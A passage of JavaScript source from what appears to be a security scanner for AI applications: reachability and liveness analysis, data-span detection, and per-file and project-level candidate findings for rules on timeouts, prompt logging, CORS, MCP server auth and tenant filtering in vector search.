      return !real.some((o) => o !== f && o.reach.tokens.has(fn.name));
    },
    caughtByCallers(fn, f) {
      let inside = false;
      // A JS function the file does not export can only be called from that file: another file's
      // function of the same name is a different function.
      for (const o of fn.local && f ? [f] : real) {
        if (o.reach.outTry.includes(fn.name)) return false;
        if (o.reach.inTry.includes(fn.name)) inside = true;
      }
      return inside;
    },
  };
}

/** Which files of the project are reachable, from the per-file reach facts. */
function reachability(perFile) {
  // Every suffix of every code file's key (lib/ai, ai) points at the files it can name.
  const byKey = new Map();
  const bySuffix = new Map();
  const nodes = [];
  for (const f of perFile) {
    if (!f.reach) continue;
    const key = stripExt(f.file);
    const node = { f, key, live: false };
    nodes.push(node);
    if (!f.reach.code) continue;
    byKey.set(key, node);
    const parts = key.split("/");
    for (let i = 0; i < parts.length; i++) {
      const sfx = parts.slice(i).join("/");
      const list = bySuffix.get(sfx);
      if (list) { if (list.length < 50) list.push(node); } else bySuffix.set(sfx, [node]);
    }
  }
  const targets = (node) => {
    const out = [];
    for (const k of node.f.reach.exact) { const t = byKey.get(k); if (t && t !== node) out.push(t); }
    for (const k of node.f.reach.tail) for (const t of bySuffix.get(k) || []) if (t !== node) out.push(t);
    return out;
  };
  // Local import edges between code files that are not tests. With none, the graph says nothing.
  let edges = 0;
  for (const n of nodes) if (n.f.reach.code && !n.f.reach.test && targets(n).some((t) => t.f.reach.code)) { edges++; break; }
  // Roots: entries (routes, pages, servers, scripts with a main) and config files naming code.
  const queue = nodes.filter((n) => (n.f.reach.entry && !n.f.reach.test) || !n.f.reach.code);
  for (const n of queue) n.live = true;
  while (queue.length) {
    const n = queue.pop();
    if (n.f.reach.code && n.f.reach.test) continue;
    for (const t of targets(n)) if (!t.live && !t.f.reach.test) { t.live = true; queue.push(t); }
  }
  const anyRoot = nodes.some((n) => n.live && n.f.reach.code);
  let importers = null;
  return {
    informative: !!edges && anyRoot,
    live(f) {
      if (!edges || !anyRoot || !f.reach) return true; // no local import, or no entry found: cannot tell
      const n = byKey.get(stripExt(f.file));
      return !n || n.live;
    },
    /** The code files that import this one (built on first use). */
    importers(f) {
      if (!importers) {
        importers = new Map();
        for (const n of nodes) if (n.f.reach.code) for (const t of targets(n)) { const l = importers.get(t) || []; l.push(n.f); importers.set(t, l); }
      }
      const n = byKey.get(stripExt(f.file));
      return (n && importers.get(n)) || [];
    },
    /** The files this one imports, the files that import it, and what those importers import. */
    near(f) {
      const n = byKey.get(stripExt(f.file));
      if (!n) return [];
      const ups = this.importers(f);
      const out = [...targets(n).map((t) => t.f), ...ups];
      for (const u of ups) { const un = byKey.get(stripExt(u.file)); if (un) for (const t of targets(un)) out.push(t.f); }
      return out;
    },
  };
}

/**
 * Spans of a file that are data, not code: JS block comments and the text of template literals (not
 * the code inside their ${ } parts), Python triple-quoted strings. Code shown in a docstring or in a
 * page of examples is not run. Sorted [start, end) pairs.
 */
function dataSpans(text, python) {
  const out = [];
  if (python) {
    for (let i = 0; i < text.length; i++) {
      const c = text[i];
      if (c === "#") { const n = text.indexOf("\n", i); i = n === -1 ? text.length : n; continue; }
      if ((c === '"' || c === "'") && text.startsWith(c + c + c, i)) {
        const end = text.indexOf(c + c + c, i + 3);
        const stop = end === -1 ? text.length : end + 3;
        out.push([i, stop]);
        i = stop - 1;
        continue;
      }
      // A one-line string: skipped so a quote inside it does not confuse the scan.
      if (c === '"' || c === "'") for (i++; i < text.length && text[i] !== c && text[i] !== "\n"; i++) if (text[i] === "\\") i++;
    }
    return out;
  }
  const stack = []; // brace depth at which each open ${ of a template literal started
  let depth = 0;
  let tplStart = -1;
  for (let i = 0; i < text.length; i++) {
    const c = text[i];
    if (tplStart !== -1) { // in template literal text
      if (c === "\\") { i++; continue; }
      if (c === "$" && text[i + 1] === "{") { out.push([tplStart, i]); stack.push(depth); depth++; tplStart = -1; i++; continue; }
      if (c === "`") { out.push([tplStart, i + 1]); tplStart = -1; }
      continue;
    }
    if (c === "/" && text[i + 1] === "/") { const n = text.indexOf("\n", i); i = n === -1 ? text.length : n; continue; }
    if (c === "/" && text[i + 1] === "*") { const n = text.indexOf("*/", i + 2); const stop = n === -1 ? text.length : n + 2; out.push([i, stop]); i = stop - 1; continue; }
    if (c === '"' || c === "'") { for (i++; i < text.length && text[i] !== c && text[i] !== "\n"; i++) if (text[i] === "\\") i++; continue; }
    // A regex literal (/```json/ strips fences in many AI files): skipped to its closing slash.
    if (c === "/" && /(?:^|[(,=:[!&|?{};+\-*%<>~^]|\breturn|\btypeof|\bcase)\s*$/.test(text.slice(Math.max(0, i - 12), i))) {
      let cls = false;
      for (i++; i < text.length && text[i] !== "\n"; i++) {
        if (text[i] === "\\") { i++; continue; }
        if (text[i] === "[") cls = true;
        else if (text[i] === "]") cls = false;
        else if (text[i] === "/" && !cls) break;
      }
      continue;
    }
    if (c === "`") { tplStart = i; continue; }
    if (c === "{") depth++;
    else if (c === "}") {
      depth--;
      if (stack.length && depth === stack[stack.length - 1]) { stack.pop(); tplStart = i; }
    }
  }
  if (tplStart !== -1) out.push([tplStart, text.length]);
  return out;
}
const inSpans = (spans, index) => {
  let lo = 0, hi = spans.length - 1;
  while (lo <= hi) {
    const mid = (lo + hi) >> 1;
    if (index < spans[mid][0]) hi = mid - 1;
    else if (index >= spans[mid][1]) lo = mid + 1;
    else return true;
  }
  return false;
};

/** Per-file candidate findings, plus the facts the project-level check needs. */
export function candidateFile(rel, text, sel) {
  const findings = [];
  const facts = { vector: null, retention: null, reach: null };
  if (!sel || !sel.size) return { findings, facts };
  if ([...REACH_RULES].some((r) => sel.has(r))) facts.reach = hasLongLine(text) && !REF_FILE_RE.test(rel) ? null : reachFacts(rel, text);
  if (facts.reach) facts.reach.held = [];
  const wantRetention = sel.has("ai-privacy.unbounded-retention");
  if (/\.prisma$/i.test(rel)) {
    if (wantRetention && !hasLongLine(text)) facts.retention = { deletes: [...schemaDeletes(text, true)], marker: false, stores: [] };
    return { findings, facts };
  }
  if (!CODE_FILE_RE.test(rel) || hasLongLine(text)) return { findings, facts };
  if (wantRetention && !TEST_PATH_RE.test(rel)) {
    const d = retentionDeletes(text);
    facts.retention = { deletes: [...d.names], marker: d.retention, stores: [] };
  }
  if (NOT_SERVED_RE.test(rel) || SCRATCH_PATH_RE.test(rel)) return { findings, facts };
  const python = /\.py$/i.test(rel);
  const lineOf = lineCounter(text);
  let spans = null;
  let fnSpans = null;
  const add = (ruleId, index, f) => {
    // A match quoted inside a string (a scanner's own rule examples, docs held in code) is data.
    if (!sel.has(ruleId) || quotedOnLine(text, index)) return;
    if (REACH_RULES.has(ruleId) && inSpans((spans ||= dataSpans(text, python)), index)) return;
    const finding = { file: rel, ruleId, line: lineOf(index), confidence: "needs_review", candidate: true, ...f };
    // Held until the project-level pass knows whether anything can run this file (and this function).
    if (REACH_RULES.has(ruleId) && facts.reach) {
      if (facts.reach.code && !FILE_LEVEL_RULES.has(ruleId)) finding.fn = namedFunctionAt(text, index, python, (fnSpans ||= functionSpans(text, python)));
      // The functions in this file that call that one: other files may reach it only through them.
      if (ruleId === "ai-reliability.no-timeout" && finding.fn) {
        const call = new RegExp(`(?<![\\w$])${finding.fn.name.replace(/\$/g, "\\$")}\\s*\\(`);
        finding.fn.via = [...new Set(fnSpans.filter((s) => s.name && s.name !== finding.fn.name && !(s.start < index && s.end > index) && call.test(text.slice(s.start, s.end))).map((s) => s.name))];
      }
      facts.reach.held.push(finding);
    }
    else findings.push(finding);
  };
  if (sel.has("ai-rag.no-tenant-filter")) facts.vector = vectorFacts(rel, text);
  // CORS and MCP servers do not need a model call in the file.
  if (sel.has("cors.credentialed-wildcard") || sel.has("cors.reflected-origin")) scanCors(rel, text, python, sel, add);
  if (sel.has("mcp.unrestricted-fs-shell") || sel.has("mcp.http-no-auth") || sel.has("mcp.token-passthrough")) scanMcp(rel, text, python, sel, add);
  if (sel.has("ai-spend.client-trusted-usage") || sel.has("ai-spend.non-atomic-credit")) scanCreditLeaks(rel, text, sel, add);
  const ai = isAiFile(text);
  const chatUi = /\.(?:[jt]sx|vue|svelte)$/i.test(rel) && CHAT_RENDER_HINT_RE.test(text);
  // A file can hold a system prompt without importing any SDK (a browser file that posts it on).
  const promptish = /role\s*:\s*['"]system['"]|system_?prompt|systemPrompt|SYSTEM_PROMPT|systemInstruction/i.test(text);
  // A tool layer with no model call of its own (tools.py dispatched by name, an MCP server with a confirm tool).
  if (!ai && sel.has("ai-agent.unconfirmed-action")) scanActionTools(rel, text, python, { tools: [] }, sel, add);
  // The browser side of a chat feature: plain script that shows what the app's AI endpoint replied, or a
  // component that renders an answer it was handed with raw HTML on.
  const showsReply = !ai && !chatUi && sel.has("ai-output.html") && !python && (AI_ENDPOINT_RE.test(text) || (/rehype-?raw/i.test(text) && ANSWER_CHILD_RE.test(text)));
  if (showsReply) scanModelOutput(rel, text, python, modelFlow(text, python, rel), new Set(["ai-output.html"]), add);
  if (!ai && !chatUi && !promptish) return { findings, facts };
  if (ai || promptish) scanPrompts(rel, text, python, sel, add);
  if (!ai && !chatUi) return { findings, facts };
  const flow = modelFlow(text, python, rel);
  scanModelOutput(rel, text, python, flow, sel, add);
  if (sel.has("ai-privacy.prompt-to-analytics")) scanAnalytics(rel, text, python, flow, add);
  if (!ai) return { findings, facts };
  scanLogging(rel, text, python, flow, sel, add);
  scanAgentLoops(rel, text, python, sel, add);
  scanActionTools(rel, text, python, flow, sel, add);
  if (sel.has("ai-spend.prompt-cache-broken-prefix")) scanBrokenPrefix(text, python, add);
  if (sel.has("ai-spend.expensive-model-for-simple-task")) scanExpensiveModel(text, add);
  if (sel.has("ai-reliability.no-timeout")) scanTimeouts(rel, text, python, add);
  if (sel.has("ai-reliability.unbounded-retry")) scanRetries(rel, text, python, add);
  if (sel.has("ai-reliability.stream-unhandled")) scanStreams(rel, text, python, add);
  if (sel.has("ai-reliability.unvalidated-json")) scanModelJson(rel, text, python, flow, add);
  if (facts.retention) {
    facts.retention.stores = retentionStores(rel, text, python, flow)
      .filter((s) => !quotedOnLine(text, s.index))
      .map((s) => ({ line: lineOf(s.index), table: s.table, norm: s.norm }));
  }
  return { findings, facts };
}

/**
 * Project-level candidate findings: vector search joins writes, queries and SQL across files, and chat
 * storage joins stores against deletes, cascades and retention jobs across files.
 */
export function candidateProject(perFile, sqlFiles, sel) {
  const findings = [];
  if (!sel) return findings;
  const graph = reachability(perFile);
  const reachable = (f) => graph.live(f);
  const ships = browserBundle(perFile, graph);
  const pkgs = perFile.filter((f) => f.reach && f.reach.pkg).map((f) => f.reach.pkg).sort((a, b) => b.dir.length - a.dir.length);
  const platformDirs = perFile.filter((f) => f.reach && f.reach.platformAuth != null).map((f) => f.reach.platformAuth);
  const extDirs = perFile.filter((f) => f.reach && f.reach.extDir != null).map((f) => f.reach.extDir);
  const localTool = (f) => { const p = pkgs.find((x) => f.file.startsWith(x.dir)); return !!p && p.kind === "local"; };
  const capped = cappedElsewhere(perFile, graph);
  // A package that installs a command (bin) and pulls in no web server: a CLI or stdio tool on the user's machine.
  const cliTool = (f) => { const p = pkgs.find((x) => f.file.startsWith(x.dir)); return !!p && !!p.binTool; };
  const live = functionLiveness(perFile, graph);
  for (const f of perFile) {
    if (!f.reach || !f.reach.held || !f.reach.held.length || !reachable(f)) continue;
    for (const h of f.reach.held) {
      const fn = h.fn;
      delete h.fn;
      // A function nothing in the project names (outside tests) never runs.
      if (fn && live.dead(f, fn)) continue;
      // Every caller already catches what this parse throws.
      if (fn && h.ruleId === "ai-reliability.unvalidated-json" && live.caughtByCallers(fn, f)) continue;
      const viaCaller = h.viaCaller;
      delete h.viaCaller;
      if (fn && viaCaller && h.ruleId === "ai-reliability.stream-unhandled" && live.caughtByCallers(fn, f)) continue;
      // Offline evaluation harnesses and debug scripts serve no one.
      if (OFFLINE_PATH_RE.test(f.file)) continue;
      if (h.ruleId === "ai-reliability.no-timeout" && capped(f, fn)) continue;
      // A local tool holds no shared server. (A Supabase Edge Function is not capped: its wall clock runs 150 s or more.)
      if (h.ruleId === "ai-reliability.no-timeout" && (f.reach.ink || localTool(f) || cliTool(f))) continue;
      // An editor extension, Electron app or terminal UI logs to the user's own machine.
      if (h.ruleId === "ai-privacy.prompt-logged" && (f.reach.ink || localTool(f))) continue;
      // The credential check lives next door (the route that mounts this handler), or the platform does it.
      if (h.ruleId === "mcp.http-no-auth" && (platformDirs.some((d) => f.file.startsWith(d)) || graph.near(f).some((n) => n.reach && n.reach.httpAuth))) continue;
      if (h.ruleId === "ai-output.html") {
        const helper = h.helper;
        delete h.helper;
        // The helper is defined next door and sanitizes (renderMarkdown in markdown.js runs DOMPurify).
        if (helper && graph.near(f).some((n) => n.reach && n.reach.sanitizers && n.reach.sanitizers.includes(helper))) continue;
        // An extension's own pages (popup, side panel, options) run under the extension CSP, which
        // blocks inline script and event handlers; content scripts run in the web page and do not.
        if (!/(?:^|\/)[\w.-]*content[\w.-]*(?:\/|\.[cm]?[jt]sx?$)/i.test(f.file) && (extDirs.some((d) => f.file.startsWith(d)) || pkgs.some((p) => p.ext && f.file.startsWith(p.dir)))) continue;
      }
      if (h.ruleId === "ai-prompt.client-system-prompt") {
        const how = h.bundled;
        delete h.bundled;
        if (!ships(f, how === "maybe")) continue;
      }
      findings.push(h);
    }
  }
  if (sel.has("ai-privacy.unbounded-retention")) for (const f of retentionFindings(perFile, sqlFiles)) findings.push(f);
  if (!sel.has("ai-rag.no-tenant-filter")) return findings;
  const files = perFile.filter((f) => f.vector && reachable(f));
  const sql = sqlVectorFindings((sqlFiles || []).filter((f) => /\.sql$/i.test(f.relPath) && !NOT_SERVED_RE.test(f.relPath)));
  const perUser = sql.perUserTable || perFile.some((f) => f.vector && f.vector.perUser);
  for (const h of sql.hits) {
    findings.push(ragFinding(h.file, h.line, `${h.fn}() searches ${h.table} (which has an owner column) with no owner condition${h.definer ? "; declared security definer, so row level security is skipped" : "; row level security is not enabled on the table"}`, "vector", h.definer ? "the function is security definer, so row level security does not apply" : "row level security is off on the table"));
  }
  if (perUser) {
    for (const f of files) {
      const q = f.vector.unfiltered[0];
      if (q) findings.push(ragFinding(f.file, q.line, `${q.store} query ${q.call}) with no owner filter, while documents are stored per user${f.vector.unfiltered.length > 1 ? ` (${f.vector.unfiltered.length} such queries in this file)` : ""}`, q.store, null));
      // An RPC whose SQL is not in the project (or is unsafe, already reported there) and passes no owner.
      const r = f.vector.rpcs.find((x) => !sql.defined.has(x.fn));
      if (r) findings.push(ragFinding(f.file, r.line, `supabase.rpc('${r.fn}') passes no user or tenant, and the function's SQL is not in this project to show it filters by auth.uid()`, "Supabase", "the match function may filter inside the database; its SQL is not here to check"));
    }
  }
  return findings;
}
